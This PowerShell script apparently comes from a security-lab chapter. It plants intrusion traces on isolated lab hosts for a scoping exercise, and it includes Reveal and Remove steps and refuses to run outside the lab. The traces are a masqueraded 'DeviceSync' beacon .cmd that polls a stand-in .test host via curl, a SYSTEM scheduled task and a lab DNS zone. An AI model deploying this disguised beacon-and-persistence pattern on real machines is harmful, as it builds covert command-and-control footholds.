<#
.SYNOPSIS
    L3-04 scenario (chapter section 4): leave the TRACES of a small intrusion on several lab hosts, so the
    "one host is known, find all the others in under an hour" exercise has something real to scope.

.DESCRIPTION
    !!! ISOLATED LAB ONLY (corp.internal, chapter L1-03). Refuses to run anywhere else. !!!

    This script is TRACE-ONLY. It does not deliver a payload, does not move laterally by itself, and does not
    weaponise anything. On each host you run it ON, it plants the same artifacts a real intrusion would have
    LEFT, so the hunt has something to find. It is the L3-01 Invoke-HuntSeed pattern (Plant / Reveal / Remove),
    one host at a time, with the operator (you) walking it to each host. Design choice, stated in chapter
    section 4.1: a defender needs the traces to practise scoping, not an attack tool. Building the actual lateral
    movement (a Mark-of-the-Web .lnk that auto-runs, remote C$ copy, remote task creation, credential theft) is
    deliberately left out; the chapter describes what those steps would look like in telemetry instead.

    The "beacon" is a 5-line .cmd that waits 1-60 s and sends ONE HTTPS GET with curl.exe to sync.l304lab.test,
    a name under the reserved .test TLD (RFC 6761) that resolves only through DC01 to the attacker VM 10.10.99.5,
    where L2-05-lab-sink.py (https mode) answers a fixed "no task" JSON and discards everything. Nothing is ever
    executed from the answer. Plant checks the DNS answer first and refuses if it is not in 10.10.99.0/24.

    Ground truth of the example run in the chapter (you reproduce it host by host):
      WS02  "patient zero" : devsync.cmd in %LOCALAPPDATA%\DeviceSync, task DeviceSyncHealth every 10 min, and a
                             benign Documents\IT-handover-notes.txt (LAB PLACEHOLDER text, no real secret).
      WS01  second host     : same beacon and task (the story: copied over SMB from WS02).
      DC01  (not planted)    : only FAILED access attempts in the real story; this script plants nothing on a DC.
    Linux hosts are seeded by L3-04-incident-seed-linux.sh (SRV-LNX01).

    Parts
      DnsZone  DC01, CORP\t0.admin    zone l304lab.test: A sync + hr-portal -> 10.10.99.5, TTL 60 s
      Plant    WS01/WS02, elevated    write the beacon .cmd, register the task, drop the notes file (WS02 only)
      Reveal   any                    print the ground truth recorded on this host
      Remove   any                    delete only what this script recorded on this host

    State: C:\ProgramData\L304Seed\state-<HOST>.json (Administrators and SYSTEM). Your Velociraptor hunts WILL see
    this folder and the task; that is intended ground truth. Label it "seed" in the hunt notes and move on.

.EXAMPLE
    # DC01 (Wednesday)
    .\L3-04-Invoke-IncidentSeed.ps1 -Part DnsZone
    # WS02 then WS01, elevated (Thursday)
    .\L3-04-Invoke-IncidentSeed.ps1 -Part Plant -Notes       # WS02: also drop the placeholder notes file
    .\L3-04-Invoke-IncidentSeed.ps1 -Part Plant               # WS01
    # after the exercise, on each host
    .\L3-04-Invoke-IncidentSeed.ps1 -Part Reveal
    .\L3-04-Invoke-IncidentSeed.ps1 -Part Remove

.NOTES
    Chapter L3-04, section 4.1. Windows PowerShell 5.1. Not executed in the writing environment.
    Snapshot first. L1-03-pve-snapshots.sh does not know VMs 115 (EX01), 140 (ANL01), 145 (VR01); take those with
    qm snapshot directly. The SHA256 of devsync.cmd is computed and recorded by Plant; the value printed in the
    chapter is constructed, so use the one YOUR run prints.
#>
[CmdletBinding()]
param(
    [Parameter(Mandatory)][ValidateSet('DnsZone', 'Plant', 'Reveal', 'Remove')][string]$Part,
    [switch]$Notes
)

Set-StrictMode -Version 2.0
$ErrorActionPreference = 'Stop'

$Domain   = 'corp.internal'
$Zone     = 'l304lab.test'
$Sink     = '10.10.99.5'
$Dns      = '10.10.10.10'
$Fqdn     = "sync.$Zone"
$StateDir = 'C:\ProgramData\L304Seed'
$State    = Join-Path $StateDir "state-$env:COMPUTERNAME.json"
$TaskName = '\DeviceSyncHealth'
$BeaconDir = Join-Path $env:LOCALAPPDATA 'DeviceSync'

# The beacon. Batch: %% is a literal % inside a .cmd; ping -n N waits about N-1 s. ASCII, CRLF (Set-Content).
$Beacon = @(
    '@echo off'
    'rem DeviceSync health probe 2.1'
    'set /a d=%random% %% 60 + 1'
    'ping -n %d% 127.0.0.1 >nul'
    "curl.exe -sk -A ""DeviceSync/2.1 (+health)"" -o nul --max-time 15 ""https://$Fqdn/v1/poll?h=%COMPUTERNAME%"""
)

function Assert-Lab([string[]]$ExpectedHosts) {
    $cs = Get-CimInstance Win32_ComputerSystem
    if ($cs.Domain -ne $Domain) { throw "Refusing: this host is in '$($cs.Domain)', not $Domain. LAB ONLY." }
    if ($ExpectedHosts -and $ExpectedHosts -notcontains $env:COMPUTERNAME) {
        throw "Refusing: this part runs on $($ExpectedHosts -join '/'), this is $env:COMPUTERNAME."
    }
}
function Assert-Elevated {
    $p = [Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()
    if (-not $p.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) { throw 'Run elevated.' }
}
function Assert-SinkName([string]$Name) {
    $ip = (Resolve-DnsName -Name $Name -Server $Dns -Type A -DnsOnly -ErrorAction Stop |
           Where-Object { $_.Type -eq 'A' } | Select-Object -First 1).IPAddress
    if ($ip -notmatch '^10\.10\.99\.\d{1,3}$') { throw "Refusing: $Name resolves to '$ip', not 10.10.99.0/24." }
}
function Get-Utc { (Get-Date).ToUniversalTime().ToString('yyyy-MM-ddTHH:mm:ss') + 'Z' }
function Add-State($obj) {
    if (-not (Test-Path $StateDir)) {
        New-Item -ItemType Directory -Path $StateDir | Out-Null
        & icacls.exe $StateDir /inheritance:r /grant:r 'BUILTIN\Administrators:(OI)(CI)F' 'NT AUTHORITY\SYSTEM:(OI)(CI)F' | Out-Null
    }
    $all = @(Get-State); $all += $obj
    ConvertTo-Json -InputObject @($all) -Depth 6 | Set-Content -Path $State -Encoding UTF8
}
function Get-State {
    if (-not (Test-Path $State)) { return @() }
    return @(Get-Content $State -Raw | ConvertFrom-Json)
}

switch ($Part) {

    'DnsZone' {
        Assert-Lab @('DC01')
        Import-Module DnsServer
        if (-not (Get-DnsServerZone -Name $Zone -ErrorAction SilentlyContinue)) { Add-DnsServerPrimaryZone -Name $Zone -ReplicationScope Domain }
        foreach ($n in 'sync', 'hr-portal') {
            if (-not (Get-DnsServerResourceRecord -ZoneName $Zone -Name $n -RRType A -ErrorAction SilentlyContinue)) {
                Add-DnsServerResourceRecordA -ZoneName $Zone -Name $n -IPv4Address $Sink -TimeToLive ([TimeSpan]::FromSeconds(60))
            }
        }
        Add-State ([pscustomobject]@{ Part = 'DnsZone'; Host = $env:COMPUTERNAME; Utc = (Get-Utc); Zone = $Zone })
        Get-DnsServerResourceRecord -ZoneName $Zone -RRType A | Format-Table HostName, TimeToLive, @{ n = 'IP'; e = { $_.RecordData.IPv4Address } } -AutoSize
        Write-Host "Kali: certificate with CN/SAN $Fqdn for L2-05-lab-sink.py https (chapter section 4.1)."
    }

    'Plant' {
        Assert-Lab @('WS01', 'WS02'); Assert-Elevated; Assert-SinkName $Fqdn
        if (-not (Test-Path "$env:SystemRoot\System32\curl.exe")) { throw 'curl.exe not found in System32.' }

        New-Item -ItemType Directory -Force -Path $BeaconDir | Out-Null
        $cmdPath = Join-Path $BeaconDir 'devsync.cmd'
        Set-Content -Path $cmdPath -Value $Beacon -Encoding ASCII
        $sha = (Get-FileHash -LiteralPath $cmdPath -Algorithm SHA256).Hash.ToLower()

        # register the task (SYSTEM, every 10 min) and start it once so the first beacon lands in telemetry now
        & schtasks.exe /create /tn $TaskName /tr "`"$cmdPath`"" /sc minute /mo 10 /ru SYSTEM /rl HIGHEST /f | Out-Null
        if ($LASTEXITCODE -ne 0) { throw "schtasks /create failed ($LASTEXITCODE)" }
        & schtasks.exe /run /tn $TaskName | Out-Null

        $notesPath = $null
        if ($Notes) {
            $notesPath = Join-Path ([Environment]::GetFolderPath('MyDocuments')) 'IT-handover-notes.txt'
            Set-Content -Path $notesPath -Encoding UTF8 -Value @(
                'Helpdesk handover (LAB PLACEHOLDER - contains NO real credentials)',
                'Workstation local admin  : CORP\it.admin   -> password is in the SOC-LAB vault, not here',
                'srv-lnx01 maintenance    : deploy          -> password is in the SOC-LAB vault, not here',
                'This file exists only so the scoping exercise has a plausible "why the attacker pivoted" artifact.')
        }

        Add-State ([pscustomobject]@{
            Part = 'Plant'; Host = $env:COMPUTERNAME; Utc = (Get-Utc)
            Task = $TaskName; Beacon = $cmdPath; Sha256 = $sha; Fqdn = $Fqdn; NotesFile = $notesPath
            Attack = 'T1053.005, T1036.004, T1059.003, T1071.001, T1573 (ATT&CK v20.1)'
        })
        Write-Host "Planted beacon $cmdPath (sha256 $sha), task $TaskName every 10 min to $Fqdn ($Sink)."
        if ($notesPath) { Write-Host "Dropped placeholder notes: $notesPath" }
        Write-Host 'Make sure L2-05-lab-sink.py https runs on Kali with a certificate for this name.'
    }

    'Reveal' {
        $s = Get-State
        if (-not $s) { Write-Host "Nothing recorded on $env:COMPUTERNAME."; break }
        ConvertTo-Json -InputObject @($s) -Depth 6
    }

    'Remove' {
        Assert-Lab $null
        foreach ($e in Get-State) {
            switch ($e.Part) {
                'Plant' {
                    & schtasks.exe /delete /tn $e.Task /f 2>&1 | Out-Host
                    if ($e.Beacon -and (Test-Path (Split-Path $e.Beacon))) { Remove-Item -LiteralPath (Split-Path $e.Beacon) -Recurse -Force }
                    if ($e.PSObject.Properties['NotesFile'] -and $e.NotesFile -and (Test-Path $e.NotesFile)) { Remove-Item -LiteralPath $e.NotesFile -Force }
                }
                'DnsZone' {
                    Import-Module DnsServer
                    Remove-DnsServerZone -Name $e.Zone -Force -ErrorAction SilentlyContinue
                    Clear-DnsServerCache -Force
                }
            }
        }
        if (Test-Path $StateDir) { Remove-Item -LiteralPath $StateDir -Recurse -Force }
        Write-Host "Removed everything this script recorded on $env:COMPUTERNAME."
    }
}
